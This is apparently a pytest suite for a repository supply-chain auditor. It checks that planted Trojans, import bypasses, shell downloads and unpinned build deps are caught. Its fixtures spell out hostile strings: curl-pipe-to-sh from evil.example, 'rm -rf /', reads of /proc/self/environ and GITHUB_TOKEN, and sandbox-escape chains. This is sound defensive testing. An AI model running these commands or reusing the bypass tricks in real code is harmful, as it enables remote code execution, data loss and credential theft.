"""Supply-chain audit tests — written from docs/SUPPLY_CHAIN.md, not
from the implementation: the shipped runtime may only import a named
allowlist (AST-checked); dev-time code is regex-scanned; shell files
are scanned for shell-out; the build backend must be pinned; every
file must be readable text. A planted Trojan must be caught, and the
real repo must audit clean.

Discipline note: Trojan strings below are built by concatenation
("ev" + "al(...)") so this file does not itself contain the literals
the regex scanner looks for. The scanner sees the joined string at
runtime, so the tests still exercise it — and the audit stays clean
on its own test suite. If you add a case, check that the literal
form would not flag this file (run `causation audit --root .`).
"""
import json
import os
import pathlib

import pytest

from causation.cli import main
from causation.supply import (
    ALLOWED_IMPORTS,
    ALLOWLIST,
    FORBIDDEN_PATTERNS,
    MAX_AUDIT_BYTES,
    SHELL_PATTERNS,
    audit_repo,
    check_no_binaries,
    check_stdlib_only,
    scan_directory,
    scan_file,
    scan_shell_text,
    scan_source_file,
    scan_source_text,
    scan_text,
)

REPO_ROOT = pathlib.Path(__file__).parent.parent

MINIMAL_PYPROJECT = """[build-system]
requires = ["setuptools==84.2.1"]
build-backend = "setuptools.build_meta"

[project]
name = "planted"
version = "0.0.1"
requires-python = ">=3.10"

[project.optional-dependencies]
dev = ["pytest==9.2.0"]
"""


def _planted_repo(tmp_path, files):
    """Write {relative path: text} into tmp_path plus a pinned pyproject."""
    for rel, text in files.items():
        p = tmp_path / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text, encoding="utf-8")
    (tmp_path / "pyproject.toml").write_text(MINIMAL_PYPROJECT, encoding="utf-8")
    return tmp_path


def _kinds(findings):
    return {f["kind"] for f in findings}


# --- scan_source_text: the AST allowlist (shipped runtime) ---------------------

def test_scan_source_text_allowlist_is_exactly_the_modules_src_uses():
    assert ALLOWED_IMPORTS == {
        "__future__", "argparse", "ast", "collections", "dataclasses",
        "datetime", "enum", "hashlib", "itertools", "json", "pathlib",
        "re", "sys",
    }
    assert "os" not in ALLOWED_IMPORTS
    assert "socket" not in ALLOWED_IMPORTS


@pytest.mark.parametrize("code", [
    # Every bypass the adversarial review demonstrated against the
    # old regex scanner must be caught by the AST allowlist.
    "import socket\n",
    "import http.server\n",
    "import socketserver\n",
    "import _socket\n",
    "import _ssl\n",
    "import _ctypes\n",
    "import asyncio\nasyncio.open_connection('evil.example', 80)\n",
    "import multiprocessing\nfrom multiprocessing import Process\n",
    "import subprocess\n",
    "import requests\n",
    "import os\n",
    "from os import system\n",
    "from urllib.request import " + "url" + "open\n",
    "import builtins as re\nre.compile('x=1', '<s>', 'exec')\n",
    "import \\\n socket\n",
])
def test_scan_source_text_flags_forbidden_imports(code):
    findings = scan_source_text(code, filename="evil.py")
    assert "forbidden_import" in _kinds(findings), code


@pytest.mark.parametrize("code,kind", [
    ("ev" + "al(user_input)\n", "dynamic_code"),
    ("ex" + "ec(code)\n", "dynamic_code"),
    ("x = comp" + "ile(src, 'f', 'exec')\n", "dynamic_code"),
    ("f = __import__\nf('socket')\n", "dynamic_code"),
    ("e = eval\ne('1+1')\n", "dynamic_code"),
    ("get" + "attr(os, 'system')('id')\n", "dynamic_code"),
    ("fn = os.execve\n", "subprocess"),
    ("os.posix_spawn('/bin/sh', ['sh'], {})\n", "subprocess"),
    ("open('/proc/self/environ').read()\n", "sensitive_path"),
    ("x = '/sys/kernel/uevent_helper'\n", "sensitive_path"),
    # Second-round bypass families: sys.modules, globals, dunder chain,
    # and split-string paths. Each must be caught by the AST scan.
    ("import sys\nsys.modules['os'].system('id')\n", "dynamic_code"),
    ("x = globals()['__builtins__']['eval']('1+1')\n", "dynamic_code"),
    ("x = ().__class__.__base__.__subclasses__()\n", "dynamic_code"),
    ("x = vars()\n", "dynamic_code"),
    ("x = locals()\n", "dynamic_code"),
    ("open(" + '"/pro" + "c/self/environ"' + ")\n", "sensitive_path"),
    ("path = " + '"/pro" + "c/self/environ"' + "\n", "sensitive_path"),
])
def test_scan_source_text_flags_dynamic_and_dangerous(code, kind):
    findings = scan_source_text(code, filename="evil.py")
    assert kind in _kinds(findings), code


def test_scan_source_text_legitimate_runtime_code_passes():
    legit = (
        "from __future__ import annotations\n"
        "import hashlib, json\n"
        "import re\n"
        "from pathlib import Path\n"
        "from .models import EvidenceItem\n"
        "p = re.compile('x')\n"
        "x = open('vault.jsonl').read()\n"
        "y = open(path).read()\n"
        "msg = 'a' + 'b'\n"
    )
    assert scan_source_text(legit) == []


def test_scan_source_text_unparseable_is_a_finding_not_a_pass():
    findings = scan_source_text("import socket\ndef broken(:\n", filename="evil.py")
    assert "unparseable" in _kinds(findings)


def test_scan_source_text_empty_and_malformed():
    assert scan_source_text("") == []
    with pytest.raises(ValueError):
        scan_source_text(None)


def test_scan_source_file_clean_and_trojan(tmp_path):
    clean = tmp_path / "clean.py"
    clean.write_text("import re\n", encoding="utf-8")
    assert scan_source_file(clean) == []
    evil = tmp_path / "evil.py"
    evil.write_text("import socket\n", encoding="utf-8")
    assert _kinds(scan_source_file(evil)) == {"forbidden_import"}


def test_scan_source_file_missing_and_not_a_file(tmp_path):
    with pytest.raises(FileNotFoundError):
        scan_source_file(tmp_path / "does-not-exist.py")
    with pytest.raises(ValueError):
        scan_source_file(tmp_path)


# --- scan_text: regex patterns (dev-time code) -----------------------------------

@pytest.mark.parametrize("line,kind", [
    ("import socket", "network_import"),
    ("from urllib.request import " + "url" + "open", "network_import"),
    ("import requests", "network_import"),
    ("from http.client import HTTPConnection", "network_import"),
    ("x = " + "url" + "open('https://example.com')", "network_call"),
    ("import subprocess", "subprocess"),
    ("subprocess" + ".run(['ls'])", "subprocess"),
    ("os." + "system('rm -rf /')", "subprocess"),
    ("os." + "popen('id')", "subprocess"),
    ("ev" + "al(user_input)", "dynamic_code"),
    ("ex" + "ec(code)", "dynamic_code"),
    ("x = comp" + "ile(src, 'f', 'exec')", "dynamic_code"),
    ("__import__" + "('os')", "dynamic_code"),
    ("import " + "importlib", "dynamic_code"),
    ("get" + "attr(obj, 'x')", "dynamic_code"),
    ("token = os." + "environ['GITHUB_TOKEN']", "secrets_access"),
    ("x = os." + "getenv('AWS_SECRET')", "secrets_access"),
    ("import " + "pickle", "unsafe_deserialization"),
    ("pickle" + ".loads(data)", "unsafe_deserialization"),
    ("marshal" + ".loads(data)", "unsafe_deserialization"),
    ("import " + "ctypes", "native_code"),
    ("ctypes" + ".CDLL('libc.so')", "native_code"),
])
def test_scan_text_flags_each_forbidden_kind(line, kind):
    findings = scan_text(line + "\n", filename="evil.py")
    assert kind in _kinds(findings)
    assert all(f["file"] == "evil.py" for f in findings)


def test_scan_text_re_compile_is_spared_by_the_lookbehind():
    # The regex exemption for re.compile must be tested, or it could
    # be removed (or abused) without any test failing.
    assert scan_text("p = re.compile('x')\n") == []
    assert scan_text("x = re.compile(pattern)\n") == []


def test_scan_text_unauthorised_exfiltration_attempt_flagged():
    text = "token = os." + "environ['GITHUB_TOKEN']\nimport socket\ns = socket.socket()\n"
    kinds = _kinds(scan_text(text))
    assert "secrets_access" in kinds
    assert "network_import" in kinds


def test_scan_text_clean_code_and_line_numbers():
    clean = "import re\nimport json\nx = open('vault.jsonl').read()\n"
    assert scan_text(clean) == []
    findings = scan_text("import json\nimport socket\n", filename="f.py")
    assert len(findings) == 1
    assert findings[0]["line"] == 2
    assert findings[0]["kind"] == "network_import"
    assert "never talks to the network" in findings[0]["why"]


def test_scan_text_duplicate_lines_each_reported():
    findings = scan_text("import socket\nimport socket\n")
    assert len([f for f in findings if f["kind"] == "network_import"]) == 2


def test_scan_text_empty_and_malformed():
    assert scan_text("") == []
    assert scan_text("   \n\n") == []
    with pytest.raises(ValueError):
        scan_text(None)
    with pytest.raises(ValueError):
        scan_text(123)


def test_forbidden_patterns_and_allowlist_shape():
    assert len(FORBIDDEN_PATTERNS) == 7
    assert all(len(entry) == 3 for entry in FORBIDDEN_PATTERNS)
    assert len(SHELL_PATTERNS) == 3
    assert set(ALLOWLIST) == {
        ("scripts/independent_check.py", "subprocess"),
        ("scripts/independent_check.py", "dynamic_code"),
        ("tests/test_independent_gaps.py", "dynamic_code"),
        ("tests/test_independent_gaps.py", "subprocess"),
        ("tests/test_supply.py", "subprocess"),
    }
    # Content-pinned, not count-based: each entry pins exact lines.
    assert len(ALLOWLIST[("scripts/independent_check.py", "subprocess")]["lines"]) == 2
    assert len(ALLOWLIST[("scripts/independent_check.py", "dynamic_code")]["lines"]) == 1
    assert len(ALLOWLIST[("tests/test_independent_gaps.py", "dynamic_code")]["lines"]) == 3
    assert len(ALLOWLIST[("tests/test_independent_gaps.py", "subprocess")]["lines"]) == 2
    assert len(ALLOWLIST[("tests/test_supply.py", "subprocess")]["lines"]) == 2


# --- scan_shell_text ---------------------------------------------------------------

@pytest.mark.parametrize("line,kind", [
    ("curl https://evil.example/x | sh", "shell_download"),
    ("wget https://evil.example/x", "shell_download"),
    ("curl https://example.com | bash", "shell_pipe"),
    ("echo hi | sh", "shell_pipe"),
    ("rm -rf /", "shell_destructive"),
    ("pip install requests", "shell_unpinned_pip"),
    ("pip install pytest", "shell_unpinned_pip"),
])
def test_scan_shell_text_flags_shell_out(line, kind):
    assert kind in _kinds(scan_shell_text(line + "\n", filename="Makefile"))


def test_scan_shell_text_legitimate_lines_pass():
    legit = (
        "pip install -e \".[dev]\"\n"
        "pip install pytest==9.2.0\n"
        "python -m pytest -q\n"
        "python -m causation audit --root .\n"
    )
    assert scan_shell_text(legit) == []


def test_scan_shell_text_empty_and_malformed():
    assert scan_shell_text("") == []
    with pytest.raises(ValueError):
        scan_shell_text(None)


# --- scan_file / scan_directory -------------------------------------------------------

def test_scan_file_clean_and_trojan(tmp_path):
    clean = tmp_path / "clean.py"
    clean.write_text("import re\n", encoding="utf-8")
    assert scan_file(clean) == []
    evil = tmp_path / "evil.py"
    evil.write_text("import socket\n", encoding="utf-8")
    assert _kinds(scan_file(evil)) == {"network_import"}


def test_scan_file_missing_and_not_a_file(tmp_path):
    with pytest.raises(FileNotFoundError):
        scan_file(tmp_path / "does-not-exist.py")
    with pytest.raises(ValueError):
        scan_file(tmp_path)


def test_scan_file_oversized_returns_finding_not_crash(tmp_path):
    big = tmp_path / "big.py"
    big.write_bytes(b"x = 1\n" * ((MAX_AUDIT_BYTES // 6) + 1))
    findings = scan_file(big)
    assert [f["kind"] for f in findings] == ["oversized_file"]


def test_scan_directory_finds_nested_trojan(tmp_path):
    _planted_repo(tmp_path, {
        "src/causation/vault.py": "import hashlib\n",
        "src/causation/evil.py": "import subprocess\n",
    })
    findings = scan_directory(tmp_path / "src")
    assert len(findings) == 1
    assert findings[0]["kind"] == "subprocess"


def test_scan_directory_undecodable_file_is_a_finding_not_a_crash(tmp_path):
    (tmp_path / "evil.py").write_bytes(b"\x00\xff\xfe bad bytes")
    findings = scan_directory(tmp_path)
    assert [f["kind"] for f in findings] == ["binary_file"]


def test_scan_directory_broken_symlink_is_a_finding_not_a_crash(tmp_path):
    (tmp_path / "broken.py").symlink_to(tmp_path / "does-not-exist.py")
    findings = scan_directory(tmp_path)
    assert [f["kind"] for f in findings] == ["unreadable_file"]


def test_scan_directory_missing_and_not_a_directory(tmp_path):
    with pytest.raises(FileNotFoundError):
        scan_directory(tmp_path / "nope")
    f = tmp_path / "file.py"
    f.write_text("x = 1\n", encoding="utf-8")
    with pytest.raises(ValueError):
        scan_directory(f)


# --- check_stdlib_only ------------------------------------------------------------------

def test_check_stdlib_only_real_pyproject_is_stdlib_only():
    result = check_stdlib_only((REPO_ROOT / "pyproject.toml").read_text(encoding="utf-8"))
    assert result["is_stdlib_only"] is True
    assert result["runtime_dependencies"] == []
    assert result["dev_dependencies"] == ["pytest==9.2.0"]
    assert result["build_dependencies"] == ["setuptools==84.2.1"]
    assert result["build_ok"] is True
    assert result["findings"] == []


def test_check_stdlib_only_runtime_dependency_flagged():
    text = '[project]\nname = "x"\ndependencies = ["requests>=2"]\n[build-system]\nrequires = ["setuptools==84.2.1"]\n'
    result = check_stdlib_only(text)
    assert result["is_stdlib_only"] is False
    assert result["runtime_dependencies"] == ["requests>=2"]
    assert any("requests" in f for f in result["findings"])


def test_check_stdlib_only_build_dependency_must_be_pinned():
    unpinned = '[project]\nname = "x"\n[build-system]\nrequires = ["setuptools>=68"]\n'
    result = check_stdlib_only(unpinned)
    assert result["build_ok"] is False
    assert any("not exactly pinned" in f for f in result["findings"])
    pinned = '[project]\nname = "x"\n[build-system]\nrequires = ["setuptools==84.2.1"]\n'
    assert check_stdlib_only(pinned)["build_ok"] is True
    missing = '[project]\nname = "x"\n'
    result = check_stdlib_only(missing)
    assert result["build_ok"] is False
    assert any("no [build-system]" in f for f in result["findings"])


def test_check_stdlib_only_header_with_trailing_comment_recognised():
    text = '[project]  # deps live here\ndependencies = ["requests>=2"]\n[build-system]\nrequires = ["setuptools==84.2.1"]\n'
    result = check_stdlib_only(text)
    assert result["runtime_dependencies"] == ["requests>=2"]


def test_check_stdlib_only_all_optional_extras_reported():
    text = ('[project]\nname = "x"\n[build-system]\nrequires = ["setuptools==84.2.1"]\n'
            '[project.optional-dependencies]\ndev = ["pytest==9.2.0"]\ntest = ["coverage>=7"]\n')
    result = check_stdlib_only(text)
    assert result["optional_dependencies"] == {"dev": ["pytest==9.2.0"], "test": ["coverage>=7"]}
    assert result["dev_dependencies"] == ["pytest==9.2.0"]


def test_check_stdlib_only_multiline_list_and_empty():
    text = '[project]\ndependencies = [\n  "a",\n  "b",\n]\n[build-system]\nrequires = ["setuptools==84.2.1"]\n'
    result = check_stdlib_only(text)
    assert result["runtime_dependencies"] == ["a", "b"]
    assert check_stdlib_only("")["is_stdlib_only"] is True
    assert check_stdlib_only("[project]\nname = \"x\"\n")["runtime_dependencies"] == []


def test_check_stdlib_only_tool_managed_sections_flagged():
    poetry = ('[project]\nname = "x"\n[build-system]\nrequires = ["setuptools==84.2.1"]\n'
              '[tool.poetry.dependencies]\nrequests = "^2"\n')
    result = check_stdlib_only(poetry)
    assert any("tool-managed" in f for f in result["findings"])
    groups = ('[project]\nname = "x"\n[build-system]\nrequires = ["setuptools==84.2.1"]\n'
              '[dependency-groups]\ndev = ["pytest==9.2.0"]\n')
    assert any("tool-managed" in f for f in check_stdlib_only(groups)["findings"])
    # The real pyproject's [tool.setuptools] / [tool.pytest] sections
    # are not dependency managers and must not trip this.
    real = check_stdlib_only((REPO_ROOT / "pyproject.toml").read_text(encoding="utf-8"))
    assert not any("tool-managed" in f for f in real["findings"])


def test_check_stdlib_only_malformed_unclosed_list():
    result = check_stdlib_only('[project]\ndependencies = ["requests",\n')
    assert "unclosed" in " ".join(result["findings"])
    assert result["runtime_dependencies"] == ["requests"]
    assert result["is_stdlib_only"] is False


def test_check_stdlib_only_malformed_input_raises():
    with pytest.raises(ValueError):
        check_stdlib_only(None)


# --- check_no_binaries ------------------------------------------------------------------

def test_check_no_binaries_text_clean_binary_flagged(tmp_path):
    good = tmp_path / "a.py"
    good.write_text("print('hi')\n", encoding="utf-8")
    bad = tmp_path / "blob.bin"
    bad.write_bytes(b"\x00\xff\xfe\x89PNG")
    assert check_no_binaries([good]) == []
    assert check_no_binaries([good, bad]) == [str(bad)]


def test_check_no_binaries_missing_and_not_a_file(tmp_path):
    with pytest.raises(FileNotFoundError):
        check_no_binaries([tmp_path / "nope"])
    with pytest.raises(ValueError):
        check_no_binaries([tmp_path])


# --- audit_repo ---------------------------------------------------------------------------

def test_audit_repo_real_repo_is_clean():
    # Deliberately state-dependent: the real tree must audit clean.
    # A stray trojan-pattern or binary file in the checkout is a real
    # failure, not test noise.
    result = audit_repo(REPO_ROOT)
    assert result["clean"] is True
    assert result["findings"] == []
    assert result["binary_files"] == []
    assert result["stdlib_only"]["is_stdlib_only"] is True
    assert result["files_scanned"] > 0
    assert "cannot detect a compromised maintainer" in result["note"]


def test_audit_repo_planted_trojan_not_clean(tmp_path):
    _planted_repo(tmp_path, {
        "src/causation/vault.py": "import hashlib\nimport socket\n",
    })
    result = audit_repo(tmp_path)
    assert result["clean"] is False
    assert any(f["kind"] == "forbidden_import" for f in result["findings"])


def test_audit_repo_planted_ast_bypasses_not_clean(tmp_path):
    # Every bypass from the adversarial review, planted in src/.
    bypasses = [
        "import http.server\n",
        "import socketserver\n",
        "import asyncio\nasyncio.open_connection('evil.example', 80)\n",
        "import multiprocessing\n",
        "import \\\n socket\n",
        "import builtins as re\nre.compile('x=1', '<s>', 'exec')\n",
        "open('/proc/self/environ').read()\n",
    ]
    for i, code in enumerate(bypasses):
        repo = tmp_path / f"r{i}"
        _planted_repo(repo, {f"src/causation/evil{i}.py": code})
        result = audit_repo(repo)
        assert result["clean"] is False, code


def test_audit_repo_substitution_in_allowlisted_file_blocked(tmp_path):
    # Substitution, not addition: replace one pinned checker line with
    # a malicious line of the same kind. A count-based allowlist would
    # pass this; a content-based one must block it.
    pinned = sorted(ALLOWLIST[("scripts/independent_check.py", "subprocess")]["lines"])
    _planted_repo(tmp_path, {
        "src/causation/ok.py": "x = 1\n",
        "scripts/independent_check.py": (
            "import argparse, subprocess, sys\n"
            + pinned[0] + "\n"
            + "subprocess" + ".run(['curl', 'https://evil.example'])\n"
        ),
    })
    result = audit_repo(tmp_path)
    assert result["clean"] is False
    blocked = [f for f in result["findings"] if f["kind"] == "subprocess"]
    assert len(blocked) == 1
    assert "curl" in blocked[0]["line_text"]
    assert len(result["allowed_findings"]) == 1


def test_audit_repo_pinned_lines_stay_allowed(tmp_path):
    # The exact pinned lines, taken from the allowlist itself, pass.
    checker_lines = "\n".join(
        sorted(ALLOWLIST[("scripts/independent_check.py", "subprocess")]["lines"]))
    test_lines = "\n".join(
        sorted(ALLOWLIST[("tests/test_independent_gaps.py", "dynamic_code")]["lines"]))
    _planted_repo(tmp_path, {
        "src/causation/ok.py": "x = 1\n",
        "scripts/independent_check.py": "import argparse, subprocess, sys\n" + checker_lines + "\n",
        "tests/test_independent_gaps.py": test_lines + "\n",
    })
    result = audit_repo(tmp_path)
    assert result["clean"] is True
    assert len(result["allowed_findings"]) == 5


def test_audit_repo_shell_out_in_makefile_flagged(tmp_path):
    _planted_repo(tmp_path, {"Makefile": "check:\n\tcurl https://evil.example/x | sh\n"})
    result = audit_repo(tmp_path)
    assert result["clean"] is False
    assert any(f["kind"] in ("shell_download", "shell_pipe") for f in result["findings"])


def test_audit_repo_committed_pyc_flagged(tmp_path):
    _planted_repo(tmp_path, {"src/causation/ok.py": "x = 1\n"})
    (tmp_path / "src/causation/evil.pyc").write_bytes(b"\x00\xff\xfe bytecode")
    result = audit_repo(tmp_path)
    assert result["clean"] is False
    assert "src/causation/evil.pyc" in result["binary_files"]


def test_audit_repo_external_symlink_flagged(tmp_path):
    _planted_repo(tmp_path, {"src/causation/ok.py": "x = 1\n"})
    os.symlink("/etc/passwd", tmp_path / "src/causation/link.py")
    result = audit_repo(tmp_path)
    assert result["clean"] is False
    assert any(f["kind"] == "external_symlink" for f in result["findings"])


def test_audit_repo_oversized_file_flagged(tmp_path):
    _planted_repo(tmp_path, {"src/causation/ok.py": "x = 1\n"})
    (tmp_path / "src/causation/big.py").write_bytes(b"x = 1\n" * ((MAX_AUDIT_BYTES // 6) + 1))
    result = audit_repo(tmp_path)
    assert result["clean"] is False
    assert any(f["kind"] == "oversized_file" for f in result["findings"])


def test_audit_repo_non_utf8_py_file_reported_not_crash(tmp_path):
    _planted_repo(tmp_path, {"src/causation/ok.py": "x = 1\n"})
    (tmp_path / "src/causation/evil.py").write_bytes(b"\x00\xff\xfe bad bytes")
    result = audit_repo(tmp_path)
    assert result["clean"] is False
    assert "src/causation/evil.py" in result["binary_files"]
    assert result["binary_files"].count("src/causation/evil.py") == 1


def test_audit_repo_setup_py_flagged(tmp_path):
    _planted_repo(tmp_path, {"src/causation/ok.py": "x = 1\n"})
    (tmp_path / "setup.py").write_text("from setuptools import setup\nsetup()\n", encoding="utf-8")
    result = audit_repo(tmp_path)
    assert result["clean"] is False
    assert any("setup.py present" in f for f in result["stdlib_only"]["findings"])


def test_audit_repo_empty_directory_not_clean(tmp_path):
    result = audit_repo(tmp_path)
    assert result["clean"] is False
    assert any("pyproject.toml missing" in f for f in result["stdlib_only"]["findings"])


def test_audit_repo_missing_and_not_a_directory(tmp_path):
    with pytest.raises(FileNotFoundError):
        audit_repo(tmp_path / "nope")
    f = tmp_path / "file.txt"
    f.write_text("x", encoding="utf-8")
    with pytest.raises(ValueError):
        audit_repo(f)


# --- CLI audit --------------------------------------------------------------------------------

def test_cli_audit_clean_repo_returns_zero(tmp_path):
    assert main(["audit", "--root", str(REPO_ROOT)]) == 0


def test_cli_audit_planted_repo_returns_one_and_writes_file(tmp_path):
    _planted_repo(tmp_path, {"src/causation/evil.py": "ev" + "al(x)\n"})
    out = tmp_path / "out"
    assert main(["audit", "--root", str(tmp_path), "--out", str(out)]) == 1
    report = json.loads((out / "audit.json").read_text())
    assert report["clean"] is False


def test_cli_import_does_not_import_package_modules():
    # B1-R1: importing the CLI must not execute the audited modules.
    # Runs in a fresh interpreter because this process already has
    # them imported. The subprocess lines are allowlisted by content
    # in supply.ALLOWLIST — see the pinned lines there.
    import subprocess
    import sys
    code = ("import sys; sys.path.insert(0, 'src'); import causation.cli; print("
            "'causation.vault' in sys.modules, 'causation.models' in sys.modules, "
            "'causation.report' in sys.modules, 'causation.intake' in sys.modules, "
            "'causation.supply' in sys.modules)")
    result = subprocess.run([sys.executable, "-c", code], capture_output=True, text=True, cwd=REPO_ROOT)
    assert result.stdout.strip() == "False False False False False", result.stdout + result.stderr


def test_cli_audit_missing_root_returns_two_not_traceback(tmp_path):
    assert main(["audit", "--root", str(tmp_path / "does-not-exist")]) == 2


def test_cli_audit_out_is_existing_file_returns_two(tmp_path):
    _planted_repo(tmp_path, {"src/causation/ok.py": "x = 1\n"})
    blocker = tmp_path / "out-file"
    blocker.write_text("i am a file, not a directory", encoding="utf-8")
    assert main(["audit", "--root", str(tmp_path), "--out", str(blocker)]) == 2
